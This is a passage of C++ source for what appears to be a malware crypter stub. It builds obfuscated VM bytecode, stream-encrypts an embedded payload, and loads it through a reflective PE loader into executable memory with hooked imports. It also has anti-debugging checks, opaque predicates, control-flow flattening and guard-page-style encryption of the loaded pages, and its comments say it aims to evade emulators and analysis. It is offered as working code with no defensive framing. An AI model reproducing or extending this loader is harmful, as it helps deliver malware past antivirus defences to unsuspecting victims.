    eOp(bc,enc,LDI_I); eR(bc,6); e64(bc,0);
    eOp(bc,enc,LDI_I); eR(bc,7); e64(bc,0xFFFFFFFFFFFFFFFFull);
    eOp(bc,enc,CMP_I); eR(bc,8); eR(bc,6); eR(bc,7);
    eOp(bc,enc,JNZ_I); eR(bc,8);
    int opq4Patch = (int)bc.size(); e32(bc, 0);
    eOp(bc,enc,HLT_I);
    int opq4End = (int)bc.size();
    { int32_t off = opq4End - (opq4Patch + 4); memcpy(&bc[opq4Patch], &off, 4); }

    // keystream
    eOp(bc,enc,MOV_I); eR(bc,6); eR(bc,3);
    eOp(bc,enc,XOR_I); eR(bc,6); eR(bc,4);
    eOp(bc,enc,ADD_I); eR(bc,6); eR(bc,5);
    eOp(bc,enc,ANDI_I); eR(bc,6); e64(bc,0xFF);
    eOp(bc,enc,NOP_I); // junk

    eOp(bc,enc,LDB_I); eR(bc,8); eR(bc,0); eR(bc,2);
    eOp(bc,enc,XOR_I); eR(bc,8); eR(bc,6);
    eOp(bc,enc,NOT_I); eR(bc,8);
    eOp(bc,enc,STB_I); eR(bc,0); eR(bc,2); eR(bc,8);
    eOp(bc,enc,MOV_I); eR(bc,8); eR(bc,8); // junk

    // key mixing
    eOp(bc,enc,MOV_I); eR(bc,6); eR(bc,3);
    eOp(bc,enc,ROL_I); eR(bc,6); eR(bc,11);
    eOp(bc,enc,XOR_I); eR(bc,6); eR(bc,4);
    eOp(bc,enc,MOV_I); eR(bc,7); eR(bc,6);
    eOp(bc,enc,ROL_I); eR(bc,8); eR(bc,0); // junk

    eOp(bc,enc,MOV_I); eR(bc,6); eR(bc,4);
    eOp(bc,enc,ROR_I); eR(bc,6); eR(bc,19);
    eOp(bc,enc,ADD_I); eR(bc,6); eR(bc,3);
    eOp(bc,enc,ADD_I); eR(bc,6); eR(bc,5);
    eOp(bc,enc,MOV_I); eR(bc,4); eR(bc,6);

    eOp(bc,enc,MULI_I); eR(bc,5); e64(bc,0x9E3779B97F4A7C15ull);
    eOp(bc,enc,XOR_I); eR(bc,5); eR(bc,7);
    eOp(bc,enc,ADDI_I); eR(bc,6); e64(bc,0); // junk

    eOp(bc,enc,MOV_I); eR(bc,3); eR(bc,7);

    eOp(bc,enc,ADDI_I); eR(bc,2); e64(bc,1);
    if (jrand() & 1) junk(); // r8 dead across iterations

    eOp(bc,enc,JMP_I);
    int32_t back = loopPos - ((int)bc.size() + 4);
    e32(bc, back);

    // patch exit jump to here
    int canaryStart = (int)bc.size();
    { int32_t off = canaryStart - (exitPatch + 4); memcpy(&bc[exitPatch], &off, 4); }
    if (jrand() & 1) junk();

    // canary
    if (canCnt > 0) {
        int n = canCnt < 8 ? canCnt : 8;
        uint32_t minOff = canOff[0];
        for (int c = 1; c < n; c++) {
            if (canOff[c] < minOff) {
                minOff = canOff[c];
            }
        }
        // r6=mask, r7=prev_actual, r5=const_1
        eOp(bc,enc,LDI_I); eR(bc,6); e64(bc,0); // mask=0
        eOp(bc,enc,LDI_I); eR(bc,7); e64(bc,0); // prev=0
        eOp(bc,enc,LDI_I); eR(bc,5); e64(bc,1); // const 1

        for (int c = 0; c < n; c++) {
            eOp(bc,enc,LDI_I); eR(bc,2); e64(bc, canOff[c]);
            eOp(bc,enc,LDB_I); eR(bc,8); eR(bc,0); eR(bc,2); // r8=actual
            eOp(bc,enc,LDI_I); eR(bc,3); e64(bc, canExp[c]);
            eOp(bc,enc,XOR_I); eR(bc,3); eR(bc,7); // r3=canExp^prev
            eOp(bc,enc,MOV_I); eR(bc,4); eR(bc,8);
            eOp(bc,enc,XOR_I); eR(bc,4); eR(bc,3); // r4=actual^expected
            eOp(bc,enc,CMP_I); eR(bc,4); eR(bc,4); eR(bc,5); // r4=(diff<1)
            eOp(bc,enc,JNZ_I); eR(bc,4);
            int okPatch = (int)bc.size(); e32(bc,0);
            eOp(bc,enc,LDI_I); eR(bc,2); e64(bc, (uint64_t)1 << c);
            eOp(bc,enc,OR_I);  eR(bc,6); eR(bc,2); // mask|=bit
            int okEnd = (int)bc.size();
            { int32_t o = okEnd - (okPatch + 4); memcpy(&bc[okPatch], &o, 4); }
            eOp(bc,enc,MOV_I); eR(bc,7); eR(bc,8); // prev=actual
        }

        // apply mask from minOff
        eOp(bc,enc,LDI_I); eR(bc,2); e64(bc, minOff);
        int applyLoop = (int)bc.size();
        eOp(bc,enc,CMP_I); eR(bc,3); eR(bc,2); eR(bc,1); // r3=(j<size)
        eOp(bc,enc,JNZ_I); eR(bc,3);
        int aplPatch = (int)bc.size(); e32(bc,0);
        eOp(bc,enc,HLT_I);
        int aplBody = (int)bc.size();
        { int32_t o = aplBody - (aplPatch + 4); memcpy(&bc[aplPatch], &o, 4); }
        eOp(bc,enc,MOV_I); eR(bc,4); eR(bc,6);
        eOp(bc,enc,ANDI_I); eR(bc,4); e64(bc,0xFF);
        eOp(bc,enc,LDB_I); eR(bc,8); eR(bc,0); eR(bc,2);
        eOp(bc,enc,XOR_I); eR(bc,8); eR(bc,4);
        eOp(bc,enc,STB_I); eR(bc,0); eR(bc,2); eR(bc,8);
        eOp(bc,enc,ADDI_I); eR(bc,2); e64(bc,1);
        eOp(bc,enc,JMP_I);
        int32_t aplBack = applyLoop - ((int)bc.size() + 4);
        e32(bc, aplBack);
    }

    return bc;
}

void vmEncryptPayload(Bytes& pay, uint64_t k1, uint64_t k2) {
    // stream cipher: xor + NOT (cuz 1 layer is boring)
    uint64_t k3 = 0x9E3779B97F4A7C15ull;
    for (size_t i = 0; i < pay.size(); i++) {
        uint8_t b = pay[i];
        uint8_t ks = (uint8_t)(((k1 ^ k2) + k3) & 0xFF);
        b ^= ks;
        b = ~b;
        pay[i] = b;
        uint64_t nk1 = ((k1 << 11) | (k1 >> 53)) ^ k2;
        uint64_t nk2 = ((k2 >> 19) | (k2 << 45)) + k1 + k3;
        k1 = nk1; k2 = nk2;
        k3 = (k3 * 0x9E3779B97F4A7C15ull) ^ k1;
    }
}

// pe loader stages
typedef int (*PEStageFn)();

#define FLAG_VEH   4
#define FLAG_CHUNK 8

static struct {
    const Bytes* data;
    void* base;
    IMAGE_DOS_HEADER* dos;
    IMAGE_NT_HEADERS64* nt;
    size_t delta;
    bool veh;
} g_pe;

static int sp_hdr() {
    if (opqFalse()) opqDead((void*)g_pe.data->data(), 64);
    if (g_pe.data->size() < sizeof(IMAGE_DOS_HEADER)) return -2;
    g_pe.dos = (IMAGE_DOS_HEADER*)g_pe.data->data();
    if (g_pe.dos->e_magic != IMAGE_DOS_SIGNATURE) return -2;
    if (g_pe.dos->e_lfanew <= 0 || (DWORD)g_pe.dos->e_lfanew > g_pe.data->size() - sizeof(IMAGE_NT_HEADERS64)) return -2;
    g_pe.nt = (IMAGE_NT_HEADERS64*)(g_pe.data->data() + g_pe.dos->e_lfanew);
    if (g_pe.nt->Signature != IMAGE_NT_SIGNATURE) return -2;
    if (opqTrue()) { // always
        if (g_pe.nt->FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64) return -2;
    } else {
        opqDead((void*)g_pe.dos, 32); return -2;
    }
    if (g_pe.nt->FileHeader.NumberOfSections > 96 || g_pe.nt->FileHeader.NumberOfSections == 0) return -2;
    DWORD sio = g_pe.nt->OptionalHeader.SizeOfImage;
    if (sio > 0x40000000 || sio == 0 || sio < g_pe.nt->OptionalHeader.SizeOfHeaders) return -2;
    if (g_pe.nt->OptionalHeader.SizeOfHeaders > g_pe.data->size()) return -2;
    return 1;
}
static int sp_map() {
    volatile int cf = 0;
    while (1) {
        if (opqFalse()) opqDead((void*)&g_pe, sizeof(g_pe));
        switch (cf) {
        case 0: {
            { PVOID b=NULL; SIZE_T sz=g_pe.nt->OptionalHeader.SizeOfImage;
              NtAllocVM((HANDLE)-1, &b, 0, &sz, MEM_COMMIT|MEM_RESERVE, PAGE_EXECUTE_READWRITE);
              g_pe.base = b; }
            if (!g_pe.base) return -2;
            cf = 1;
        } break;
        case 1: {
            size_t hdrSize = g_pe.nt->OptionalHeader.SizeOfHeaders;
            if (hdrSize > g_pe.data->size()) {
                hdrSize = g_pe.data->size();
            }
            memcpy(g_pe.base, g_pe.data->data(), hdrSize);
            cf = 2;
        } break;
        case 2: {
            IMAGE_SECTION_HEADER* sect = IMAGE_FIRST_SECTION(g_pe.nt);
            int ns = g_pe.nt->FileHeader.NumberOfSections;
            for (int i = 0; i < ns; i++) {
                if (sect[i].SizeOfRawData == 0) continue;
                DWORD srcOff = sect[i].PointerToRawData;
                DWORD dstOff = sect[i].VirtualAddress;
                DWORD sz     = sect[i].SizeOfRawData;
                if (srcOff + sz < srcOff) continue; // overflow
                if (dstOff + sz < dstOff) continue;
                if (srcOff + sz > g_pe.data->size()) continue;
                if (dstOff + sz > g_pe.nt->OptionalHeader.SizeOfImage) continue;
                memcpy((BYTE*)g_pe.base + dstOff, g_pe.data->data() + srcOff, sz);
            }
            if (opqTrue()) { cf = 3; } else { opqDead((void*)&g_pe, 8); return -2; }
        } break;
        case 3: return 2;
        default: return -2;
        }
    }
}
static int sp_reloc() {
    volatile int cf = 0;
    while (1) {
        if (opqFalse()) opqDead((void*)&g_pe.delta, sizeof(g_pe.delta));
        switch (cf) {
        case 0: {
            g_pe.delta = (size_t)g_pe.base - g_pe.nt->OptionalHeader.ImageBase;
            if (g_pe.delta != 0) { cf = 1; } else { cf = 3; }
        } break;
        case 1: {
            auto* relDir = &g_pe.nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
            if (relDir->Size > 0 && relDir->VirtualAddress < g_pe.nt->OptionalHeader.SizeOfImage) {
                cf = 2;
            } else {
                cf = 3;
            }
        } break;
        case 2: {
            auto* relDir = &g_pe.nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
            auto* rel = (IMAGE_BASE_RELOCATION*)((BYTE*)g_pe.base + relDir->VirtualAddress);
            BYTE* relEnd = (BYTE*)g_pe.base + relDir->VirtualAddress + relDir->Size;
            while ((BYTE*)rel + sizeof(IMAGE_BASE_RELOCATION) <= relEnd && rel->VirtualAddress > 0) {
                if (rel->SizeOfBlock < sizeof(IMAGE_BASE_RELOCATION)) break;
                DWORD count = (rel->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);
                WORD* list = (WORD*)(rel + 1);
                for (DWORD i = 0; i < count; i++) {
                    WORD type = list[i] >> 12;
                    if (type == IMAGE_REL_BASED_DIR64) {
                        size_t target = (size_t)rel->VirtualAddress + (list[i] & 0xFFF);
                        if (target + sizeof(size_t) <= g_pe.nt->OptionalHeader.SizeOfImage) {
                            size_t* p = (size_t*)((BYTE*)g_pe.base + target);
                            *p += g_pe.delta;
                        }
                    } else if (type != IMAGE_REL_BASED_ABSOLUTE) {
                        return -2;
                    }
                }
                rel = (IMAGE_BASE_RELOCATION*)((BYTE*)rel + rel->SizeOfBlock);
            }
            cf = 3;
        } break;
        case 3: return 3;
        default: return -2;
        }
    }
}
static int sp_import() {
    // light CFF
    volatile int cf = 0;
    while (1) {
        if (opqFalse()) opqDead((void*)&g_pe, sizeof(g_pe));
        switch (cf) {
        case 0: {
            auto* impDir = &g_pe.nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
            DWORD imgSz = g_pe.nt->OptionalHeader.SizeOfImage;
            if (impDir->Size > 0 && impDir->VirtualAddress < imgSz) { cf = 1; } else { cf = 3; }
        } break;
        case 1: {
            auto* impDir = &g_pe.nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
            DWORD imgSz = g_pe.nt->OptionalHeader.SizeOfImage;
            auto* imp = (IMAGE_IMPORT_DESCRIPTOR*)((BYTE*)g_pe.base + impDir->VirtualAddress);
            BYTE* impEnd = (BYTE*)g_pe.base + impDir->VirtualAddress + impDir->Size;
            int dllCount = 0;
            while ((BYTE*)(imp + 1) <= impEnd && imp->Name && dllCount < 256) {
                dllCount++;
                if (imp->Name >= imgSz) { imp++; continue; }
                HMODULE mod = LoadLibraryA((char*)((BYTE*)g_pe.base + imp->Name));
                if (mod) {
                    if (imp->FirstThunk >= imgSz) { imp++; continue; }
                    auto* thunk = (IMAGE_THUNK_DATA64*)((BYTE*)g_pe.base + imp->FirstThunk);
                    DWORD oth = imp->OriginalFirstThunk ? imp->OriginalFirstThunk : imp->FirstThunk;
                    if (oth >= imgSz) { imp++; continue; }
                    auto* orig = (IMAGE_THUNK_DATA64*)((BYTE*)g_pe.base + oth);
                    int impLimit = 10000;
                    while (orig->u1.AddressOfData && impLimit-- > 0) {
                        if (IMAGE_SNAP_BY_ORDINAL64(orig->u1.Ordinal)) {
                            thunk->u1.Function = (size_t)GetProcAddress(mod, (char*)(orig->u1.Ordinal & 0xFFFF));
                        } else {
                            auto* name = (IMAGE_IMPORT_BY_NAME*)((BYTE*)g_pe.base + orig->u1.AddressOfData);
                            FARPROC real = GetProcAddress(mod, name->Name);
                            const char* dllName = (const char*)((BYTE*)g_pe.base + imp->Name);
                            FARPROC hook = nullptr;
                            char dbuf[32], nbuf[64];
                            for (int h = 0; h < g_hookCount; h++) {
                                sdec2(dbuf, g_hooks[h].dll, g_hooks[h].dllLen, g_hooks[h].key);
                                sdec2(nbuf, g_hooks[h].name, g_hooks[h].nameLen, g_hooks[h].key);
                                if (!_stricmp(dllName, dbuf) && !strcmp(name->Name, nbuf)) {
                                    *g_hooks[h].realStore = real;
                                    hook = g_hooks[h].wrapper;
                                    break;
                                }
                            }
                            thunk->u1.Function = hook ? (size_t)hook : (size_t)real;
                        }
                        thunk++;
                        orig++;
                    }
                    if (impLimit <= 0 && orig->u1.AddressOfData) return -2;
                    imp->OriginalFirstThunk = 0;
                    imp->Name = 0;
                }
                imp++;
            }
            cf = 2;
        } break;
        case 2: {
            g_pe.nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].VirtualAddress = 0;
            g_pe.nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].Size = 0;
            cf = 3;
        } break;
        case 3: return 4;
        default: return -2;
        }
    }
}
static int sp_go() {
    using EntryPoint = void(WINAPI*)();
    EntryPoint entry = (EntryPoint)((BYTE*)g_pe.base + g_pe.nt->OptionalHeader.AddressOfEntryPoint);
    // evade emulator OEP pattern matching
    volatile EntryPoint ep = entry;
    if (opqFalse()) opqDead((void*)&ep, sizeof(ep)); // never
    __asm__ __volatile__("callq *(%0)" : : "r"(&ep) : "memory");
    return -1;
}

//  VEH
static CRITICAL_SECTION g_vehLock;
static uintptr_t g_vehBase;
static size_t   g_vehSize;
static uint64_t g_vehKey;
static HANDLE   g_vehWatchdog;
static volatile LONG g_vehStop;
static PVOID    g_vehHandle;

struct VehPage { uintptr_t addr; DWORD lastTick; };
static VehPage g_vehCache[256];
static int     g_vehCacheCnt;

struct PageRange { DWORD pgStart; DWORD pgEnd; DWORD origProt; };
static PageRange g_vehProt[96];
static int       g_vehProtCnt;

static DWORD sectToProt(DWORD chars) {
    // map section characteristics to PAGE_* constant
    bool ex = (chars & 0x20000000) != 0;
    bool rd = (chars & 0x40000000) != 0;
    bool wr = (chars & 0x80000000) != 0;
    if (ex && rd && wr) return PAGE_EXECUTE_READWRITE;
    if (ex && rd)       return PAGE_EXECUTE_READ;
    if (ex && wr)       return PAGE_EXECUTE_READWRITE;
    if (ex)             return PAGE_EXECUTE;
    if (rd && wr)       return PAGE_READWRITE;
    if (rd)             return PAGE_READONLY;
    if (wr)             return PAGE_READWRITE;
    return PAGE_READONLY;
}

static DWORD lookupOrigProt(uintptr_t pg) {
    DWORD num = (DWORD)((pg - g_vehBase) >> 12);
    for (int i = 0; i < g_vehProtCnt; i++) {
        if (num >= g_vehProt[i].pgStart && num <= g_vehProt[i].pgEnd) {
            return g_vehProt[i].origProt;
        }
    }
    return PAGE_EXECUTE_READWRITE; // fallback
}

static void vehPageXor(BYTE* p, size_t sz, uint64_t k, uintptr_t addr) {
    uint64_t s = k ^ (addr >> 12);
    for (size_t i = 0; i < sz; i++) {
        s = s * 0x9E3779B97F4A7C15ull + 0x517CC1B727220A95ull;
        p[i] ^= (BYTE)(s >> 32);
    }
}

static DWORD WINAPI vehWatchdogProc(LPVOID) {
    while (!g_vehStop) {
        { LARGE_INTEGER d; d.QuadPart = -500000; NtDelay(FALSE, &d); }
        EnterCriticalSection(&g_vehLock);
        DWORD now = GetTickCount();
        for (int i = 0; i < g_vehCacheCnt; ) {
            if (now - g_vehCache[i].lastTick > 200) {
                uintptr_t pg = g_vehCache[i].addr;
                DWORD old;
                //stop all access, any faulting thread blocks in VEH on our CS
                { PVOID b=(PVOID)pg; SIZE_T sz=0x1000; NtProtVM((HANDLE)-1,&b,&sz,PAGE_NOACCESS,&old); }
                { PVOID b=(PVOID)pg; SIZE_T sz=0x1000; NtProtVM((HANDLE)-1,&b,&sz,PAGE_READWRITE,&old); }
                vehPageXor((BYTE*)pg, 0x1000, g_vehKey, pg);
                { PVOID b=(PVOID)pg; SIZE_T sz=0x1000; NtProtVM((HANDLE)-1,&b,&sz,PAGE_NOACCESS,&old); }
                g_vehCache[i] = g_vehCache[--g_vehCacheCnt];
            } else { i++; }
        }
        LeaveCriticalSection(&g_vehLock);
    }
    return 0;
}

__attribute__((used)) static LONG CALLBACK vehHandler(EXCEPTION_POINTERS* ex) {
    if (ex->ExceptionRecord->ExceptionCode != EXCEPTION_ACCESS_VIOLATION) {
        return EXCEPTION_CONTINUE_SEARCH;
    }
    if (opqFalse()) return EXCEPTION_CONTINUE_SEARCH; // never: parity predicate
    uintptr_t fault = (uintptr_t)ex->ExceptionRecord->ExceptionInformation[1];
    if (fault < g_vehBase || fault >= g_vehBase + g_vehSize) {
        return EXCEPTION_CONTINUE_SEARCH;
    }
    uintptr_t pg = fault & ~(uintptr_t)0xFFF;
    EnterCriticalSection(&g_vehLock);
    // check if already decrypted (race)
    for (int i = 0; i < g_vehCacheCnt; i++) {
        if (g_vehCache[i].addr == pg) {
            g_vehCache[i].lastTick = GetTickCount();
            LeaveCriticalSection(&g_vehLock);
            return EXCEPTION_CONTINUE_EXECUTION;
        }
    }
    DWORD old;
    { PVOID b=(PVOID)pg; SIZE_T sz=0x1000; NtProtVM((HANDLE)-1,&b,&sz,PAGE_READWRITE,&old); }
    vehPageXor((BYTE*)pg, 0x1000, g_vehKey, pg);
    { PVOID b=(PVOID)pg; SIZE_T sz=0x1000; NtProtVM((HANDLE)-1,&b,&sz,lookupOrigProt(pg),&old); }
    if (g_vehCacheCnt < 256) {
        g_vehCache[g_vehCacheCnt].addr = pg;
        g_vehCache[g_vehCacheCnt].lastTick = GetTickCount();
        g_vehCacheCnt++;
    } else {
        // evict oldest
        int oldest = 0;
        for (int i = 1; i < 256; i++) {
            if (g_vehCache[i].lastTick < g_vehCache[oldest].lastTick) {
                oldest = i;
            }
        }
        uintptr_t evict = g_vehCache[oldest].addr;
        // fence: stop all access, VEH blocked on our CS
        { PVOID b=(PVOID)evict; SIZE_T sz=0x1000; NtProtVM((HANDLE)-1,&b,&sz,PAGE_NOACCESS,&old); }
        { PVOID b=(PVOID)evict; SIZE_T sz=0x1000; NtProtVM((HANDLE)-1,&b,&sz,PAGE_READWRITE,&old); }
        vehPageXor((BYTE*)evict, 0x1000, g_vehKey, evict);
        { PVOID b=(PVOID)evict; SIZE_T sz=0x1000; NtProtVM((HANDLE)-1,&b,&sz,PAGE_NOACCESS,&old); }
        g_vehCache[oldest].addr = pg;
        g_vehCache[oldest].lastTick = GetTickCount();
    }
    LeaveCriticalSection(&g_vehLock);
    return EXCEPTION_CONTINUE_EXECUTION;
}

static void vehCleanup() {
    g_vehStop = 1;
    if (g_vehWatchdog) { LARGE_INTEGER t; t.QuadPart = -20000000; NtWaitObj(g_vehWatchdog,FALSE,&t); NtClose(g_vehWatchdog); g_vehWatchdog = NULL; }
    RemoveVectoredExceptionHandler(g_vehHandle);
    DeleteCriticalSection(&g_vehLock);
}

static int sp_veh() {
    if (!g_pe.veh) return 5;
    if (opqFalse()) opqDead((void*)&g_vehKey, sizeof(g_vehKey)); // never
    g_vehBase = (uintptr_t)g_pe.base;
    g_vehSize = (g_pe.nt->OptionalHeader.SizeOfImage + 0xFFF) & ~0xFFF;
    std::mt19937_64 rng(GetTickCount64() ^ (uint64_t)(uintptr_t)&rng);
    g_vehKey = rng();
    InitializeCriticalSection(&g_vehLock);
    DWORD hdrEnd = (g_pe.nt->OptionalHeader.SizeOfHeaders + 0xFFF) & ~0xFFF;
    g_vehProtCnt = 0;
    IMAGE_SECTION_HEADER* sect = IMAGE_FIRST_SECTION(g_pe.nt);
    int ns = g_pe.nt->FileHeader.NumberOfSections;
    // std::clamp here
    if (ns < 0) ns = 0; if (ns > 96) ns = 96;
    for (int i = 0; i < ns; i++) {
        if (sect[i].SizeOfRawData == 0) continue;
        DWORD va = sect[i].VirtualAddress;
        DWORD sz = sect[i].SizeOfRawData;
        if (va >= g_vehSize) continue;
        if (va + sz < va || va + sz > g_vehSize) {
            sz = g_vehSize - va;
        }
        DWORD end = (va + sz + 0xFFF) & ~0xFFF;
        if (end < va) continue;
        // record protection for this section
        DWORD prot = sectToProt(sect[i].Characteristics);
        DWORD ps = va >> 12;
        DWORD pe = (end - 1) >> 12;
        if (g_vehProtCnt < 96) {
            g_vehProt[g_vehProtCnt].pgStart  = ps;
            g_vehProt[g_vehProtCnt].pgEnd    = pe;
            g_vehProt[g_vehProtCnt].origProt = prot;
            g_vehProtCnt++;
        }
        for (DWORD off = va & ~0xFFF; off < end; off += 0x1000) {
            if (off < hdrEnd) continue; // skip header overlap
            BYTE* p = (BYTE*)g_pe.base + off;
            DWORD old;
            { PVOID b=p; SIZE_T sz=0x1000; NtProtVM((HANDLE)-1,&b,&sz,PAGE_READWRITE,&old); }
            vehPageXor(p, 0x1000, g_vehKey, (uintptr_t)p);
            { PVOID b=p; SIZE_T sz=0x1000; NtProtVM((HANDLE)-1,&b,&sz,PAGE_NOACCESS,&old); }
        }
    }
    g_vehHandle = AddVectoredExceptionHandler(1, vehHandler);
    g_vehStop = 0;
    { HANDLE th=NULL; NtCreateTh(&th,THREAD_ALL_ACCESS,NULL,(HANDLE)-1,(PVOID)vehWatchdogProc,NULL,0,0,0,0,NULL); g_vehWatchdog=th; }
    return 5;
}

bool runInMem(const Bytes& data, bool veh) {
    static PEStageFn stages[] = {
        sp_hdr, sp_map, sp_reloc, sp_import, sp_veh, sp_go
    };
    g_pe.data = &data;
    g_pe.base = nullptr;
    g_pe.veh = veh;
    int stage = 0;
    while (stage >= 0) {
        if (stage >= (int)(sizeof(stages)/sizeof(stages[0]))) return false;
        noiseDecrypt();
        if (opqFalse()) opqDead((void*)stages, sizeof(stages)); // never
        stage = stages[stage]();
    }
    if (veh) vehCleanup();
    return stage == -1;
}

// stage dispatch
typedef int (*StageFn)();

static struct {
    char self[MAX_PATH];
    Bytes blob;
    DWORD off;
    Tail* t;
    BYTE* vmCodePtr;
    BYTE* payPtr;
    Bytes pay;
    uint64_t k1, k2;
    DWORD nvmOff;   // v7.5: offset of the VM-protected nonce region
} g_st;

static int s_chk() {
    // light CFF
    volatile int cf = 0;
    while (1) {
        if (opqFalse()) opqDead(g_st.self, 64);
        switch (cf) {
        case 0: {
            initStrings();
            if (!g_ss) { sysInit(); sysBind(); }
            NtSetInfo((HANDLE)-2, 0x11, NULL, 0);
            cf = 1;
        } break;
        case 1: {
            if (isDebugged()) return -2;
            noiseDecrypt();
            { ULONG dbg = 0; NtQuery((HANDLE)-1, 0x1F, &dbg, sizeof(dbg), NULL); if (!dbg) return -2; }
            if (opqTrue()) { cf = 2; } else { opqDead(g_st.self, 32); return -2; }
        } break;
        case 2: {
            GetModuleFileNameA(NULL, g_st.self, MAX_PATH);
            cf = 3;
        } break;
        case 3: return 1;
        default: return -2;
        }
    }
}
static int s_ld() {
    volatile int cf = 0;
    while (1) {
        if (opqFalse()) opqDead(g_st.self, 128);
        switch (cf) {
        case 0: {
            noiseDecrypt();
            g_st.blob = loadFile(g_st.self);
            if (g_st.blob.size() < 0x2000 + NVM_REGION_SZ + 0x14 + TAIL_SER_MAX) return -2;
            cf = 1;
        } break;
        case 1: {
            uint64_t baseKey = stubHash(g_st.blob);
            // v7.5 layout: [stub][NvmHead][tail TLV stream][overlay chunks][tailOff (4)][junk (16)]
            // tailOff is XOR'd with baseKey (the nonce -- and thus stubKey -- is not
            // available until the NVM region has been VM-decrypted)
            if (g_st.blob.size() < 0x14) return -2;
            g_st.nvmOff = *(DWORD*)&g_st.blob[g_st.blob.size() - 0x14] ^ (DWORD)(baseKey & 0xFFFFFFFF);
            if (g_st.nvmOff < 0x400 || (size_t)g_st.nvmOff + NVM_REGION_SZ + TAIL_SER_MAX > g_st.blob.size()) return -2;
            g_st.off = g_st.nvmOff + NVM_REGION_SZ;
            if (opqTrue()) { cf = 2; } else { opqDead(g_st.blob.data(), 32); return -2; }
        } break;
        case 2: {
            if ((size_t)g_st.off + TAIL_SER_MAX > g_st.blob.size()) return -2;
            return 2;
        }
        default: return -2;
        }
    }
}
static int s_prs() {
    // light CFF
    static Tail _ts;
    Bytes interleaved;
    uint64_t stubKey = 0;
    int nChunks = 0;
    VMK _vmk;
    volatile int cf = 0;
    while (1) {
        if (opqFalse()) opqDead(g_st.self, 256);
        switch (cf) {
        case 0: {
            noiseDecrypt();
            // v7.5 (#4): recover the nonce through its own VM, then derive stubKey
            uint64_t baseKey = stubHash(g_st.blob);
            BYTE nonce[16];
            {
                NvmHead nv;
                memcpy(&nv, &g_st.blob[g_st.nvmOff], sizeof(nv));
                for (int i = 0; i < NVM_CODE_SZ; i++) nv.vmCode[i] ^= (BYTE)(baseKey >> ((i * 3) & 63));
                for (int i = 0; i < (int)sizeof(nv.subtables); i++)
                    ((BYTE*)nv.subtables)[i] ^= (BYTE)(baseKey >> ((i * 5) & 63));
                uint64_t dispKey = nv.dispKeyX ^ baseKey;
                VMK nk; uint8_t phN[8]; memcpy(phN, &baseKey, 8);
                vmkInit(nk, baseKey, phN); vmkStep(nk, 16);
                uint64_t nk1, nk2; vmkFin(nk, nk1, nk2);
                memcpy(nonce, nv.encNonce, 16);
                vmRun(nonce, 16, nv.vmCode, NVM_CODE_SZ, (const BYTE*)nv.subtables, nv.dispOff, dispKey, nk1, nk2);
            }
            stubKey = mixNonce(baseKey, nonce);
            memset(nonce, 0, sizeof(nonce));
            // v7.5 (#2/#3): decrypt the TLV stream in place, then parse (decoy records skipped)
            uint32_t tseed = (uint32_t)(stubKey ^ (uint64_t)g_st.blob.size());
            tlvCrypt(&g_st.blob[g_st.off], TAIL_SER_MAX, tseed);
            if (!parseTail(g_st.blob, g_st.off, _ts, g_st.off + TAIL_SER_MAX)) return -2;
            g_st.t = &_ts;
            // de XOR metadata fields
            g_st.t->origSz ^= (DWORD)(stubKey & 0xFFFFFFFF);
            g_st.t->packSz ^= (DWORD)((stubKey >> 32) & 0xFFFFFFFF);
            g_st.t->flags  ^= (BYTE)((stubKey >> 16) & 0xFF);
            // de XOR dispKey, canary, vmCodeSz
            uint64_t realDispKey = g_st.t->dispKey ^ stubKey;
            g_st.t->vmCodeSz ^= (DWORD)((stubKey >> 8) & 0xFFFFFFFF);
            g_st.t->canaryCnt ^= (BYTE)(stubKey & 0xFF);
            for (int si = 0; si < (int)sizeof(g_st.t->canaryOff); si++) {
                ((BYTE*)g_st.t->canaryOff)[si] ^= (BYTE)(stubKey >> ((si*7)&63));
            }
            for (int si = 0; si < (int)sizeof(g_st.t->canaryExp); si++) {
                g_st.t->canaryExp[si] ^= (BYTE)(stubKey >> ((si*11)&63));
            }
            for (int si = 0; si < 8; si++) g_st.t->payHash[si] ^= (BYTE)(stubKey >> ((si*13)&63));
            vmkInit(_vmk, stubKey, g_st.t->payHash);
            // de XOR sig with stubKey
            char sigBuf[8]; memcpy(sigBuf, g_st.t->sig, 8);
            for (int si = 0; si < 8; si++) {
                sigBuf[si] ^= (BYTE)(stubKey >> (si*8));
            }
            if (memcmp(sigBuf, _pd_sig, 8)) return -2;
            // restore dispKey
            g_st.t->dispKey = realDispKey;
            if (opqTrue()) {
                cf = (g_st.t->flags & FLAG_CHUNK) ? 1 : 2;
            } else {
                opqDead(g_st.blob.data(), 64); return -2;
            }
        } break;
        case 1: {
            // decrypt chunk fields
            nChunks = g_st.t->chunkCnt ^ (BYTE)((stubKey >> 24) & 0xFF);
            if (nChunks < 1 || nChunks > 4) return -2;
            for (int si = 0; si < nChunks; si++) {
                g_st.t->chunkOff[si] ^= (DWORD)(stubKey >> ((si*11)&63));
            }
            for (int si = 0; si < nChunks; si++) {
                g_st.t->chunkSz[si] ^= (DWORD)(stubKey >> ((si*17)&63));
            }
            for (int si = 0; si < nChunks; si++) {
                g_st.t->chunkOrder[si] ^= (BYTE)(stubKey >> ((si*13)&63));
            }
            // dual thread
            {
                BYTE* overlayStart = g_st.blob.data() + g_st.off + TAIL_SER_MAX;
                // overlay ends at the tailOff field (4) + trailing junk (16) = 0x14
                SIZE_T overlayLen = (SIZE_T)(g_st.blob.size() - 0x14 - (g_st.off + TAIL_SER_MAX));
                // v7.5: decode the XXTEA key words from the tail; masks derive from stubKey
                DWORD encWords[4], masks[4];
                for (int j = 0; j < 4; j++) {
                    encWords[j] = g_st.t->pxEnc[j];
                    masks[j] = pxKeyMask(stubKey, j);
                }
                PxTR_Context pxCtx;
                pxCtx.target = overlayStart;
                pxCtx.length = overlayLen;
                pxCtx.enc = encWords;
                pxCtx.mask = masks;
                pxCtx.fenceEvent = CreateEventA(NULL, FALSE, FALSE, NULL);
                if (pxCtx.fenceEvent) {
                    HANDLE hA=NULL, hB=NULL;
